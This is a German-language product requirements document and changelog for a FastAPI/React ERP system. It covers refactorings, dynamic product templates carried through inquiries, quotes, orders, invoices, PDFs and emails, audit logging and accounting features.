# Business Central ERP - Product Requirements Document

## Original Problem Statement
Inventory management system ("Lager") with complete overhaul, core data model refactoring, and logistics module rebuild.

## Core Requirements (Summary)
### 1-55. Vorherige Features - COMPLETED

### 56. Refactoring TransportCalculatorModal.js - COMPLETED 2026-03-30
- 925Z -> 6 Dateien (Shell ~124Z)

### 57. Refactoring CustomerDetailPage.js - COMPLETED 2026-03-30
- 1301Z -> 9 Dateien (Shell ~131Z)

### 58. Refactoring ArticleDetailPage.js - COMPLETED 2026-03-30
- 1255Z -> 5 Dateien (Shell ~117Z)

### 59. Refactoring PurchaseInquiriesPage.js - COMPLETED 2026-03-30
- 1212Z -> 7 Dateien (Shell ~93Z)

### 60. Refactoring ProductSettingsPage.js - COMPLETED 2026-03-30
- 1163Z -> 4 Dateien, 42 duplizierte CRUD-Funktionen eliminiert (Shell ~82Z)

### 61. Refactoring SalesInquiriesPage.js - COMPLETED 2026-03-30
- 1073Z -> 3 neue Dateien + bestehende Subkomponenten

### 62. Refactoring email_service + pdf_service (DRY via template_renderer) - COMPLETED 2026-02
- `pdf_service.py`: Entfernt `_format_template_value`, `YES_NO_MAP`, alte `_escape` und Hauptteil von `_build_template_specs`. Delegiert jetzt komplett an `template_renderer.build_template_specs_html`. (~100 Zeilen)
- `email_service.py`: Group-Split-Logik (common vs. per-pos-diff) war 2× dupliziert (je ~25 Zeilen). Konsolidiert via neuer `template_renderer.split_group_specs()`.
- `template_renderer.py`: Single Source of Truth für Template-Wert-Rendering (Alternativen, select/multiselect, toggle, date). Neu: `split_group_specs(items, templates_map, language)`.
- Verifiziert: Email-Preview, Sales-Quote PDF, Purchase-Order PDF (alle 200 OK).


### 63. Ausmistung Produkt-Einstellungen: 11 Legacy-Felder entfernt - COMPLETED 2026-02
- **Entfernt**: `material_finishes`, `print_motifs`, `die_cut_types`, `adhesive_strip_types`, `bundling_types`, `zip_closure_types`, `box_types`, `filling_types`, `roll_types`, `inlay_types`, `packaging_types`
- **Behalten**: `material_types`, `print_sides_options`, `color_count_options` (+ Produkt-Übersetzungen-Tab unverändert)
- **Frontend**: `useProductSettings.js` (PROPERTY_CATEGORIES 14→3), `ProductSettingsPage.js` (Gruppen-Logik vereinfacht), `propertyResolver.js` (Map 14→3 Felder), `BusinessRulesPage.js` (Klebverschluss+Stanzung Mappings entfernt), Dropdowns in `ArticleVariantModal.js`, `InquiryPositionCard.js`, `AddPositionModal.js` entfernt
- **Backend**: `models/settings.py` (ProductSettings 14→3 Felder), `routes/settings.py` (processing-options + packaging-options Endpoints entfernt, print-options bereinigt, Seed aktualisiert)
- **DB-Migration**: `scripts/migrate_remove_legacy_product_fields.py` – entfernt die 11 Legacy-Listen aus `product_settings` + entfernt alle 20+ Legacy-Flat-Felder (`material_finish`, `die_cut_type`, `has_die_cut`, `box_type` etc.) aus articles, purchase_inquiries, sales_inquiries, sales_quotes, purchase_orders, order_confirmations, invoices, credit_notes, packing_lists, running_sheets
- **Verifiziert**: Product-Settings-API liefert nur 3 Listen, Legacy-Keys im Response fehlen ✓. Sales-Quote-PDF, PO-PDF, Invoice-PDF, Email-Preview alle 200 OK. UI zeigt 3 Sektionen.


## Architecture
- **Frontend:** React + Shadcn UI
- **Backend:** FastAPI + MongoDB
- **3rd Party:** Resend (Email), WeasyPrint (PDF), Make.com (Webhooks)

### 62. "Jetzt verpacken"-Badge in Packliste - COMPLETED 2026-03-30
### 63. Frachtgruppe/Paletten-Gruppe Umbau - COMPLETED 2026-03-30
### 64. Wareneingang: Ausklappbare Positionen - COMPLETED 2026-03-30
### 65. Anhaenge in Bestellungen/Produktionsplan/Wareneingang - COMPLETED 2026-03-30
### 66. Kundeninfos-Block in Angebot und AB - COMPLETED 2026-03-30
### 67. Max. Palettenhoehe & Versand/Lager-Info global - COMPLETED 2026-03-31
### 69. Automatische Ausgangs-Rechnung nach Warenausgang - COMPLETED 2026-04-01
### 71. Seed-Daten: Material-Typen & Produkt-Übersetzungen - COMPLETED 2026-04-01
### 72. Gesamtbetrag-Berechnung bei Varianten - BUGFIX 2026-04-01
### 73. Palettentyp aus Kundenstamm in Laufzettel und Verpackung - COMPLETED 2026-04-01
### 74. Shipping-Info Fallback ohne Laufzettel - COMPLETED 2026-04-01
### 75. Gesamtbetrag nach Freigabe - BUGFIX 2026-04-01
### 76. Rechnungs-Status & Auto-Rechnung & Provision - BUGFIX 2026-04-01
### 77. Verifizierung Kundeninfo-Fallback & AB-Transportkosten - VERIFIED 2026-04-01
### 78. Schmückung speichern - BUGFIX 2026-04-01
### 79. Transportrechner Gewicht 0 - BUGFIX 2026-04-01
### 80. Packliste: Automatische Badges für Liefer-KW - DONE 2026-04-05
### 81. Refactoring: Pricing & Address Utils konsolidiert - DONE 2026-04-05
### 82. Packliste: KW-Anpassung in aufgeklappter Position - DONE 2026-04-05
### 83. Frachtgruppe: Nur gleiche Kunden - DONE 2026-04-05
### 84. Palettengruppe: "Palette fertig" Button entfernt - DONE 2026-04-05
### 85. Hebebühne-Anzeige in Lager & Logistik - DONE 2026-04-05
### 86. Palettenhöhe-Berechnung in Palettengruppe gefixt - DONE 2026-04-05
### 87. Liefer-KW Update in Packliste gefixt - DONE 2026-04-05
### 88. HB-Badges aufgeräumt - DONE 2026-04-05
### 89. Fracht-Gewicht korrekt vorbefüllt + in Positionen angezeigt - DONE 2026-04-05
### 90. Neuer Workflow: Produktionsplan → Wareneingang - DONE 2026-04-05
### 91. Phase 1 Buchhaltung: Storno-Rechnung - DONE 2026-04-05
### 92. Phase 2 Buchhaltung: Gutschrift / Rechnungskorrektur - DONE 2026-04-05
### 93. Phase 3 Buchhaltung: Skonto & Zahlungsbestätigung - DONE 2026-04-05
### 94. Phase 4 Buchhaltung: Vorkasse & Schlussrechnung - DONE 2026-04-05
### 95. Phase 5 Buchhaltung: Mahnwesen - DONE 2026-04-05
### 96. Phase 6 Buchhaltung: Eingangsrechnungen - Positionsabgleich - DONE 2026-04-05
### 97. Refactoring: OutgoingInvoicesTab.js Modals ausgelagert - DONE 2026-04-05
### 98. Bugfixes: Anhänge EA + Calculator Modal + EK in Bestellungen - DONE 2026-04-06
### 99. Bugfix: Gewichtsberechnung Logistik/Fracht (Gramm vs. Kilogramm) - DONE 2026-04-06
### 100. Einstellungsseite: Einheiten-Standards & Nummernkreise - DONE 2026-04-06
### 101. UI-Verbesserung: Rechnungen Aktionen-Spalte aufgeräumt - DONE 2026-04-06
### 102. Eingangsrechnungen: Auto-Positionsübernahme - DONE 2026-04-06
### 103. Bugfix: Bestellungs-Gesamtbetrag (EK statt VK) - DONE 2026-04-06
### 104. Bugfix: Angebots-Varianten-Gesamtberechnung - DONE 2026-04-06
### 105. Bugfix: Ausgangsrechnung aus Warenausgang - fehlende Daten - DONE 2026-04-06
### 106. Rename: variant_name → variant_number + Artikelnummer in Rechnung - DONE 2026-04-06
### 107. Gutschrift-Verrechnung im Zahlungsmodal - DONE 2026-04-06
### 108. Zahlungsverlauf-Aktion im 3-Punkte-Dropdown - DONE 2026-04-06

### 109. Zahlungsart-Dropdown im Zahlungsmodal - DONE 2026-04-06
- **Backend `payment-info`**: Gibt `customer_payment_method` aus Kundenstammdaten zurück (Default: bank_transfer)
- **Backend `confirm-payment`**: Speichert `payment_method` im `payments`-Array der Rechnung
- **Frontend PaymentModal**: Dropdown mit 6 Optionen (Überweisung, Lastschrift, Kreditkarte, Bar, PayPal, Scheck), vorausgefüllt aus Kundenstammdaten
- **Frontend PaymentHistoryModal**: Zeigt Zahlungsart als Badge pro Zahlung
- **Getestet**: 100% (4/4 Backend + Frontend E2E, iteration_112.json)

### 110. Deployment-Analyse - DONE 2026-04-06
- **.gitignore bereinigt**: Korrupte `-e`-Zeilen und 6 duplizierte Environment-File-Sektionen entfernt
- **test_credentials.md** in .gitignore aufgenommen (Sicherheit)
- **Deployment-Status**: Alle Blocker behoben. Warnungen (DB-Query-Optimierung) sind non-blocking.
- **CORS**: Korrekt auf `*` gesetzt, für Produktion ggf. einschränken

### 111. Rechnungskorrektur: Editierbare Positionen (Teilgutschrift) - DONE 2026-04-06
- **Vorher**: Alle Positionen wurden 1:1 aus der Originalrechnung übernommen – keine Möglichkeit für Teilgutschriften
- **Nachher**: CreditNoteModal mit editierbarer Positionstabelle: Mengen anpassbar (max = Originalmenge), Preise anpassbar, Positionen entfernbar
- **Live-Berechnung**: Netto, MwSt und Gutschriftbetrag (brutto) werden automatisch aktualisiert
- **Submit-Button**: Zeigt aktuellen Gutschriftbetrag, deaktiviert bei leeren Positionen oder Betrag = 0
- **Getestet**: 100% (8/8 Backend + Frontend E2E, iteration_113.json)

### 112. Schlussrechnung: Modal mit editierbaren Positionen - DONE 2026-04-06
- **Vorher**: Nur window.confirm() Dialog ohne Bearbeitungsmöglichkeit
- **Nachher**: FinalInvoiceModal mit editierbarer Positionstabelle (Mengen, Preise), Vorkasse-Betrag Anzeige, Live-Differenzberechnung
- **Differenz-Labels**: Nachzahlung (orange), Gutschrift (grün), Ausgeglichen (grau) mit Epsilon-Toleranz für Floating-Point
- **Backend**: Akzeptiert `final_items` Array mit angepassten Werten
- **Getestet**: 100% (8/8 Backend + Frontend E2E, iteration_114.json)

### 113. Dynamischer Formular-Builder für Produkt-Templates - DONE 2026-04-19
- **Admin**: Neue Seite `/settings/product-templates` (admin-only)
  - CRUD von Templates mit Namen, Beschreibung, aktiv/inaktiv
  - Felder: text, number, textarea, select, multiselect, toggle, date
  - Drag & Drop + Pfeil-Buttons zum Reordnern
  - Pflichtfeld-Flag, Optionen-Editor, Platzhalter, Hilfetext
  - Versionierung: Jede Feldänderung erhöht Version + Snapshot in `product_template_versions`
  - Feld-Bibliothek (wiederverwendbare Felder)
  - Live-Vorschau des generierten Formulars
- **Integration**: Template-Picker & DynamicFormRenderer in Verkaufs- & Einkaufsanfragen-Positionen
  - `template_id`, `template_version`, `template_values` auf InquiryItem / PurchaseInquiryItem
- **Backend**: `/api/product-templates/*`, `/api/field-library/*` (models/product_template.py, routes/product_templates.py)
- **DB**: Collections `product_templates`, `product_template_versions`, `field_library`

### 114. Template-Propagation durch Quote/Order/Confirmation - DONE 2026-04-19
- **Modelle erweitert**: `QuoteItem` bekommt ebenfalls `template_id`/`template_version`/`template_values` → damit tragen SalesQuote, PurchaseOrder und OrderConfirmation die Template-Werte automatisch
- **Backend-Conversion-Pfade**:
  - Sales Inquiry → Sales Quote (`convert-to-quote`)
  - Sales Inquiry → Purchase Inquiry (`convert-to-purchase`)
  - Purchase Inquiry → Sales Quote (`convert-to-quote` in purchase.py)
  - Sales Quote → Purchase Order (`convert-to-purchase-order`) – copy-through via `dict(item)`
  - Purchase Order → Order Confirmation (auto bei status=ordered) – copy-through via `items`
- **Read-Only-Anzeige**: `TemplateValuesDisplay` Komponente gerendert in:
  - SalesInquiryItemCard, PurchaseInquiryItemCard, QuoteItemCard (auch für OrderConfirmation), OrderItemCard (PurchaseOrder)
  - Cache pro Template/Version, Darstellung nach Schema-Reihenfolge, Fallback bei gelöschten Templates
- **E2E getestet (curl)**: komplette Kette Inquiry → Quote → Order → Confirmation persistiert alle Werte ✅

### 115. Template-Select Bug (leerer State) - DONE 2026-04-19
- **Problem**: User meldete – Template-Auswahl hatte keinen Effekt. Root Cause: 3 sequentielle `onUpdate(field, value)` Calls mit stale Closure in `updatePosition` → nur letzter Call persistiert.
- **Fix**: Neue `updatePositionFields(index, patch)` Methode mit `setPositions(prev => ...)` functional form → atomares State-Update. `TemplateFieldsSection` nutzt jetzt einzelnes `onChange(patch)` Prop.

### 117. Produkt-Templates: Artikel-1:1-Bindung + Template-first Anfragen - DONE 2026-04-19
- **Architektur-Umstellung**: Produkt-Templates sind jetzt an Artikel gebunden (1:1, unique constraint auf aktive Templates).
- **Auto-Load**: Bei Artikelauswahl in Sales- und Purchase-Inquiry lädt das passende Template automatisch (kein Dropdown mehr).
- **Felder aus Position entfernt** (leben jetzt im Template): bundling_type, box_type, box_quantity, packaging_type, filling_type, roll_type, inlay_type, zip_closure_type, adhesive_strip_type, die_cut_type, print_motif, print_motif_custom, material_finish
- **Im InquiryItem/QuoteItem bleiben** (Kern-Spezifikation): material, material_thickness, material_alternatives, print_sides, color_count, width, length, weight_per_1000, bottom_*, compound_materials, staffed_prices
- **Feld-Bibliothek gesseedet**: 12 Standard-Felder (Bündelung, Karton, Karton-Menge, Verpackungsart, Füllung, Rollen, Inlay, Zip-Verschluss, Klebestreifen, Stanzung, Druck-Motiv, Material-Finish) mit vordefinierten Optionen via `POST /api/field-library/seed-defaults` (idempotent)
- **Alternativen-Support auf dynamischen Feldern**: Admin kann pro Feld `allow_alternatives=true` setzen (nur für text/number/select). Inquiry zeigt dann "+ Alternative" Button. Werte werden als `{primary, alternatives: []}` gespeichert.
- **Fingerprint-Update**: Backend + Frontend slimmed auf Kern-Felder. Alternativen-Struktur wird korrekt gehandhabt (nur `primary` fließt in Hash).
- **Neue Endpoints**: `GET /api/articles/{id}/template`, `POST /api/field-library/seed-defaults`
- **Versioning bleibt**: Jede Feld-Änderung inkrementiert Version + Snapshot (altes Safety-Net)
- **Tests**: 10 Fingerprint-Tests + 7 Backend-Binding-Tests (Testing Agent iteration_116.json)
- **Fix vom Testing Agent**: InquiryFormHelpers.js Helper-Funktionen (getStatusLabel/getStatusClassName/getUserShortName) wurden bei Rewrite verloren → wieder ergänzt
- **Cleanup**: Obsolete Feld-Kopien in convert_inquiry_to_quote + convert_inquiry_to_purchase + Purchase→Quote entfernt


- **Problem**: Duplicate-Detection (`generate_variant_property_hash` Backend + `generateItemFingerprint` Frontend) berücksichtigte die neuen `template_values` nicht → Positionen mit unterschiedlichen Template-Eigenschaften (z.B. `eilauftrag=true` vs `false`) wurden fälschlich als Duplikat zusammengeführt.
- **Fix Backend** (`routes/helpers.py`): Neue `normalize_template_value` + `normalize_template_values` mit stabiler Normalisierung für string/number/bool/list/dict. `generate_variant_property_hash` enthält jetzt `properties['template_values']`. **Nur `template_values`** werden gehasht – nicht `template_id`/`template_version`, damit semantisch gleiche Werte über verschiedene Template-Versionen/IDs weiterhin als Duplikat erkannt werden.
- **Fix Frontend** (`utils/itemFingerprint.js`): Exakt gespiegelte Normalisierung (`normalizeTemplateValue` / `normalizeTemplateValues`).
- **Semantik**: Leere/falsy Defaults (None/""/False/0) werden als "abwesend" behandelt → keine Fingerprint-Drift wenn Felder nachträglich zum Template hinzugefügt/entfernt werden.
- **Tests** (`backend/tests/test_template_fingerprint.py`, **10/10 passed**): Normalisierung, Sortierung, Version-Unabhängigkeit, Template-ID-Unabhängigkeit, Falsy-Äquivalenz, Key-Reihenfolge.
- **Parität verifiziert**: Frontend und Backend liefern identische Template-Normalisierungs-Strings über 10 Testcases.
- **E2E getestet (curl)**: komplette Kette Inquiry → Quote → Order → Confirmation persistiert alle Werte ✅

### 118. Edit-Modus Einkaufsanfrage: Template-Werte editierbar - DONE 2026-04-22
- **Problem 1**: `SpecSection` reichte `apiClient` nicht an `SpecEditForm` weiter → `DynamicFormRenderer` wurde im Edit-Modus nicht gerendert.
- **Problem 2**: `saveInquiry` in `PurchaseInquiryDetailPage.js` übergab `template_id`/`template_version`/`template_values` nicht an den PUT-Payload und schickte noch obsolete Felder (bundling_type, box_type, packaging_type, filling_type, roll_type, inlay_type, zip_closure_type, adhesive_strip_type, die_cut_type, print_motif, print_motif_custom, material_finish, processing/print/packaging_alternatives) → Template-Bearbeitungen gingen beim Speichern verloren.
- **Fix**: 
  - `SpecSection` reicht `apiClient` durch (PurchaseInquiryItemCard.js).
  - `initializeEditForm` übernimmt Template-Felder mit Priorität Purchase → Sales Inquiry.
  - `saveInquiry` sendet nur noch Kern-Spezifikation + `template_id`/`template_version`/`template_values`.
- **Sales-Seite**: Sales-Edit läuft über `useSalesInquiries` + `SalesInquiryFormView` → bereits korrekt (Template-Felder via `...item` spread + explizites Mapping im submit).
- **Tested**: E2E via Playwright: Edit-Mode zeigt Template-Form, Material- + Template-Änderungen persistieren nach Save (Alternativen inklusive).

### 119. PDF-Generierung: Template-Werte in Angebot/AB/Bestellung - DONE 2026-04-22
- **Problem**: Angebots-/AB-/Bestellungs-PDFs rendern noch obsolete statische Felder (bundling_type, box_type, packaging_type, filling_type, roll_type, inlay_type, zip_closure_type, adhesive_strip_type, die_cut_type, print_motif, material_finish) via `PROPERTY_SPEC_FIELDS`, aber diese Felder existieren nicht mehr auf den Positions-Modellen. Dadurch waren die neuen `template_values` im PDF gar nicht sichtbar.
- **Fix pdf_service.py**:
  - `PROPERTY_SPEC_FIELDS` + alle Referenzen komplett entfernt.
  - `material_finish` / `print_motif` aus `_build_item_specs` + `_build_variant_material_desc` entfernt.
  - Neue Methoden `set_templates_data(templates_map)` + `_resolve_template_schema(id, version)` + `_build_template_specs(item, language)` + `_format_template_value(field, value, language)`.
  - Unterstützt: text / number / select (Option-Label statt Key) / multiselect / toggle (Ja/Nein DE/EN/TR) / date (DD.MM.YYYY) / Alternativen-Struktur `{primary, alternatives: []}` → "primary (Alt: alt1, alt2)".
  - Template-Specs werden an die bestehenden Position-Specs angehängt.
- **Fix routes/helpers.py**: Neue Helper-Funktion `load_templates_for_items(items)` lädt Version-Snapshots aus `product_template_versions` + Fallback auf aktuelles Template aus `product_templates`.
- **Fix Routes**: Alle 6 PDF-Endpunkte rufen `load_templates_for_items()` und `pdf_service.set_templates_data(...)` vor der PDF-Generierung:
  - `GET /sales-quotes/{id}/pdf`
  - `POST /sales-quotes/{id}/send-email`
  - `GET /order-confirmations/{id}/pdf`
  - `POST /order-confirmations/{id}/send-email`
  - `GET /purchase-orders/{id}/pdf`
  - `POST /purchase-orders/{id}/send-email`
- **E2E getestet via curl + pdftotext**: Template-Werte (Bündelung, Inlay (Option-Label), Druck-Motiv + Alternativen, uiui + numerische Alternativen, Verpackungsart) sichtbar in Angebots-, Bestellungs- und AB-PDF.

### 120. "Template duplizieren"-Button im Admin-UI - DONE 2026-04-22
- **UI**: Neuer "Duplizieren"-Button in `ProductTemplatesPage.js` (Copy-Icon) neben "Deaktivieren". Öffnet Modal mit Name-Input (vorbefüllt "{name} (Kopie)") + optionalem Artikel-Select (nur Artikel ohne aktives Template werden angezeigt).
- **Logik**: Clont `fields[]` inkl. `options`, `required`, `allow_alternatives`, `default_value`, `placeholder`, `help_text`, `library_field_id` – ohne `id` (Backend vergibt neue UUIDs). Sendet via bestehendem `POST /api/product-templates` → Backend unique-article-constraint greift automatisch.
- **UX**: Toast mit Anzahl übernommener Felder, neues Template wird auto-selektiert.
- **E2E getestet (Playwright)**: Modal rendert korrekt, 4 Artikel-Optionen, Duplizierung → neues Template "Full E2E (Copy Test)" mit 5 Feldern (v1), automatisch selektiert. Cleanup via DELETE erfolgreich.

### 121. Produktionsplan: Template-Werte sichtbar in Position - DONE 2026-04-23
- **UI**: `TemplateValuesDisplay` (compact) in `ProductionPlanItemDetails.js` unter den Spec-Spalten eingebaut.
- **Obsolete `propertyFields`-Liste entfernt**: `adhesive_strip_type`, `die_cut_type`, `bundling_type`, `box_type`, `inlay_type`, `zip_closure_type`, `roll_type`, `packaging_type` (existieren nicht mehr in Item-Modellen, lebten als statische Liste im UI fort).
- **`material_finish`, `print_motif`** aus `materialText` / `printText` entfernt.
- **Prop-Chain**: `apiClient` durchgereicht von `ProductionPlanPage` → `ProductionPlanTable` → `ProductionPlanRow` → `ProductionPlanItemDetails` → `ItemCard`.
- **E2E getestet (Playwright)**: Zeile aufklappen zeigt Template-Card mit allen 5 Feldern inkl. Alternativen-Darstellung "(Alt: 342)" und numerischen Alternativen "(Alt: 5)".

### 122. Angebots-Freigabe: Template-Alternativen-Auflösung - DONE 2026-04-23
- **Problem**: Nach der Angebotsphase sind Alternativen nicht mehr relevant — AB, Bestellung, Produktionsplan und PDFs zeigten unnötig `"Wert (Alt: x, y)"`-Anzeigen.
- **Fix**: `ApprovalModal.js` komplett umgebaut auf Template-Alternativen (obsolete `material_alternatives` / `print_alternatives` / `processing_alternatives` / `packaging_alternatives`-UI-Blöcke entfernt).
- **UX**: Bei "Angebot freigeben" erscheint pro Position eine **"Produkt-Template (Alternativen)"**-Sektion mit je einem Select pro Feld, das `{primary, alternatives[]}` enthält. Options: primary ("— Original") + alle alternatives ("— Alt. 1/2/…"). Label aus Template-Schema (via `/product-templates/{id}/versions/{v}`), Select-Options werden über `optionLabel` vom technischen Key auf sprechendes Label gemappt.
- **Datenfluss**: Beim Submit werden für jedes Feld mit Alternativen die Struktur `{primary, alternatives}` durch den gewählten Einzelwert ersetzt (Typ-Erhaltung: Strings bleiben Strings, Numbers bleiben Numbers). Dann folgt `PUT /sales-quotes/{id}` → `POST /sales-quotes/{id}/approve`.
- **Ab Freigabe propagiert der aufgelöste Einzelwert** automatisch in AB, Bestellung, Produktionsplan und alle PDFs (bestehendes Template-Rendering blendet "Alt:" nicht an, wenn kein Array vorhanden).
- **E2E getestet (Playwright + MongoDB)**: Alle 4 Alternativen-Felder angezeigt, User-Änderungen übernommen (10er statt 5er, 342 statt 242), Integer-Typ bei `uiui` erhalten, Status korrekt auf "approved" gesetzt.

### 123. Wareneingang + Produktionsplan: Template-Werte + Alternativen ausblenden - DONE 2026-04-23
- **Problem 1 (Wareneingang)**: Fehlende Template-Werte, stattdessen obsolete statische Felder (bundling_type, box_type, packaging_type, etc.) – diese lagen nur noch als Response aus `/warehouse/incoming/items` vor (None), wurden aber im UI (propertyFields-Liste) gerendert.
- **Problem 2 (Produktionsplan)**: Template-Werte wurden bereits angezeigt, aber noch **inklusive "Alt: …"-Hinweisen** obwohl die Alternativen nach Angebotsfreigabe keine Bedeutung mehr haben.
- **Fix Wareneingang**:
  - Backend `/warehouse/incoming/items`: obsolete Felder entfernt, `template_id` + `template_version` + `template_values` hinzugefügt.
  - Frontend `WarenEingangTab.js`: Obsolete `propertyFields`-Liste & `material_finish`/`print_motif` aus materialText/printText entfernt. `TemplateValuesDisplay` mit `showAlternatives={false}` eingebaut. `apiClient` an `ItemDetailPanel` durchgereicht.
- **Fix Produktionsplan**: `TemplateValuesDisplay` in `ProductionPlanItemDetails.js` mit `showAlternatives={false}` konfiguriert.
- **Fix TemplateValuesDisplay**: Neues Prop `showAlternatives` (default `true`). Bei `false` werden `{primary, alternatives}` nur als primary-Wert gerendert.
- **E2E getestet (Playwright + curl)**: Wareneingang zeigt Template-Card mit Produkt-Werten ohne Alt-Hinweis. Produktionsplan zeigt keine `(Alt: …)` mehr. Backend-Response enthält `template_values`.

### 124. Rest-Stellen: Rechnung / Laufzettel / Bestellung-AB PDFs / Template-Werte - DONE 2026-04-23
- **Rechnungen**:
  - `InvoiceItem` + `InvoiceItemCreate` um `template_id`, `template_version`, `template_values` erweitert (obsolete Legacy-Felder bleiben für historische Daten).
  - `build_article_description()` in `invoices.py` auf Template-Values-Rendering umgebaut: obsolete `PROP_FIELDS`-Liste + `FINISH_MAP` + `print_motif` entfernt. Lädt `product_template_versions` (Snapshot) oder `product_templates` (fallback). Alternativen-Struktur `{primary, alternatives}` wird nur als primary gerendert.
  - 3 Prefill-Stellen (delivery note, AB direct, AB fallback) übergeben `template_id/version/values`.
  - Invoice-PDF-Endpunkte (`get_invoice_pdf`, `send_invoice_email`) laden Templates via `load_templates_for_items()`.
- **PDF-Service**: `_build_item_specs`, `_build_template_specs`, `_format_template_value` um `show_alternatives`-Parameter erweitert (default `True`). Generatoren: Angebot=`True`, AB/Bestellung/Rechnung=`False`.
- **Laufzettel (RunningSheetModal)**: `material_finish` aus `formatItemMaterial` entfernt. Neue `formatTemplateValuesForInfo()` lädt Template-Schemas via apiClient und prefillt `info`-Feld mit "Label: Wert"-Zeilen.
- **E2E getestet (curl + pdftotext)**: 
  - Invoice-PDF (INV-2026-00001): Template-Werte sichtbar · Alt-count = 0 ✅
  - PO-PDF (BEST-2026-00001): Alt-count = 0 ✅
  - Confirmation-PDF: Alt-count = 0 ✅
  - Quote-PDF: Zeigt approved primary-Werte (Alt war nach Approval bereits aufgelöst) ✅
  - Prefill-from-AB liefert `description` mit nur-primary Werten ✅

### 125. Maße/Gewicht-Block immer sichtbar auf Detailseiten - DONE 2026-04-23
- **Problem**: `Maße`- und `Gewicht`-Blöcke wurden nur gerendert, wenn `width`/`length`/`bottom_*`/`header_size`/etc. gesetzt sind. Bei Anfragen/Angeboten mit leeren Dimensions fehlte die Zeile komplett → User wusste nicht, dass das Feld existiert.
- **Fix**: Äußere Conditional-Render entfernt in: `SalesInquiryItemCard`, `QuoteItemCard`, `PurchaseInquiryItemCard`, `OrderItemCard`. Maße + Gewicht werden jetzt immer als 2-Spalten-Grid angezeigt. Leere Werte → `-`.
- **E2E getestet**: Sales-Inquiry-Detail zeigt nun `Maße: -` und `Gewicht: -` statt gar nichts. Post-befüllte Datensätze (AB, PO) zeigen weiterhin "7.8 x 10 mm | Header: 89".

### 126. Edit-Modus Bestellung + AB: DynamicFormRenderer für Template - DONE 2026-04-23
- **Problem**: Bestellung-Detail (`OrderItemCard`) und AB-Detail (`QuoteItemCard` wird in `OrderConfirmationDetailPage` benutzt) zeigten im Bearbeiten-Modus noch die alten, obsoleten Spezifikation-Blöcke (Material-Finish-Select · Print-Motiv-Select · Verarbeitung-Grid mit Stanzung/Klebestreifen/Bündelung/Druckverschluss · Verpackung-Grid mit Karton/Befüllung/Rolle/Verpackungsart). Template-Werte konnten nicht editiert werden.
- **Fix OrderItemCard.js** (Bestellung-Detail):
  - Obsolete Blöcke entfernt.
  - Material bleibt (Material + Stärke). Maße hinzugefügt (Breite/Länge/Gewicht). Druck bleibt (Druckseiten + Farben).
  - Lädt Template via `/articles/{id}/template` (bei Edit-Start) und rendert `DynamicFormRenderer` unter Kern-Feldern. Änderungen gehen via `updateItem(index, 'template_values', vals)` in den State.
- **Fix QuoteItemCard.js** (Angebot + AB-Detail):
  - Analoger Umbau (obsolete Blöcke raus, DynamicFormRenderer rein).
  - Material-Grid von 3 auf 2 Spalten reduziert (Oberfläche weg), Druck-Grid von 3 auf 2 (Motiv weg).
- **Save-Flow**: `saveOrder` (PO) + `saveConfirmation` (AB) senden die vollständigen `items`-Arrays → `template_values` wird automatisch persistiert.
- **E2E getestet (Playwright)**: Beide Detail-Seiten im Edit-Modus rendern Template-Wrapper + alle Template-Feld-Labels. Legacy-Felder (finish/print_motif/box_type/die_cut/bundling) sind alle entfernt ✅

### 127. Änderungs-Historie (Audit-Log) für AB + Bestellungen - DONE 2026-04-23
- **Motivation**: Nach Angebotsfreigabe konnten Template-Werte + Kernfelder in AB/PO editiert werden, ohne dass die Änderungen nachvollziehbar waren → problematisch für Reklamationen, Produktion, Lieferantenkommunikation.
- **Backend**:
  - `OrderConfirmation` + `PurchaseOrder` Modelle um `audit_log: List[Dict] = []` erweitert.
  - Neue Helper-Funktion `build_item_audit_entries(old_items, new_items, user_email, context)` in `routes/helpers.py`: vergleicht alte vs. neue Items position-weise, trackt Kernfelder (`quantity`, `price_per_1000`, `purchase_price_per_1000`, `material`, `material_thickness`, `width`, `length`, `weight_per_1000`, `print_sides`, `color_count`) + alle `template_values.<key>`.
  - `PUT /purchase-orders/{id}` und `PUT /order-confirmations/{id}` rufen Helper auf und appenden Einträge.
  - Value-Normalisierung (int vs float, None vs "") um False-Positives zu vermeiden.
- **Frontend**:
  - Neue `AuditLogCard.js` in `/components/shared/`: aufklappbare Tabelle mit Spalten Wann/Wer/Position/Feld/Alt/Neu.
  - Lädt Template-Schema (wenn `templateId` gesetzt), um `template_values.<key>` in sprechende Labels (`Bündelung`) zu übersetzen und Select-Values in Option-Labels (`foil → Folie`) zu mappen.
  - Alt-Werte rot, Neu-Werte grün, Sortierung newest-first.
  - Eingebaut in `PurchaseOrderDetailPage` und `OrderConfirmationDetailPage` unter "Notizen"/"NotesSection".
- **E2E getestet (curl + Playwright)**: PUT /purchase-orders mit geänderter Menge (90000→91000) + template_values.bundling_type (5er→20er) → audit_log mit 2 Einträgen. UI zeigt beide mit korrekten Labels + Timestamps.

### 128. Produkt-Template: Übersetzungen (EN/TR) für Dropdown-Optionen - DONE 2026-04-23
- **Feature**: Select/Multiselect-Optionen können nun pro Sprache (EN, TR) Labels tragen. `placeholder` + `help_text` entfernt.
- **Datenmodell**: `FieldOption.translations: dict` (Key = ISO-Code). Backend-Routes leiten Werte in `_build_options` durch.
- **UI**: `ProductTemplatesPage.js` → zwei zusätzliche Inputs (EN, TR) pro Option im `FieldEditor`.

### 129. Produkt-Template: Interner Wert automatisch aus Label - DONE 2026-04-23
- **Feature**: Der "Wert (intern)"-Input pro Option wurde komplett entfernt. Backend generiert den Key via `slugify(label)`; Duplikate erhalten `_2`, `_3`… Suffixe.
- **Backend**: `FieldOptionCreate.value` → `Optional[str]`. Neuer Helper `_build_options(raw_options)` zentral in `product_templates.py` (Create-/Update-/Seed-/Library-Pfade).
- **Frontend**: Input `option-value-{i}` entfernt, nur noch Label (DE) + EN + TR sichtbar.

### 130. Emails auf dynamische Template-Values umgestellt - DONE 2026-04-23
- **Problem**: Email-Vorschauen und versendete Mails nutzten noch die alten hardcodierten Felder (`material`, `bundling_type`, `box_type`, `print_sides`, ...) und ignorierten Template-Translations.
- **Fix**:
  - Neuer Shared-Renderer `services/template_renderer.py` (`resolve_template_schema`, `format_template_value`, `build_template_specs(_html)`).
  - `pdf_service._resolve_template_schema` delegiert nun an den Shared-Renderer.
  - `email_service`: `set_templates_data`, `_build_template_specs_html` hinzugefügt. Alle 4 Legacy-Spec-Blöcke in `generate_quote_email_html` (Sales-Quote + AB), `generate_purchase_order_email_html`, `generate_purchase_inquiry_email_html` (grouped + ungrouped) und `generate_purchase_inquiry_positions_html` (grouped + ungrouped) durch dynamische Template-Specs ersetzt.
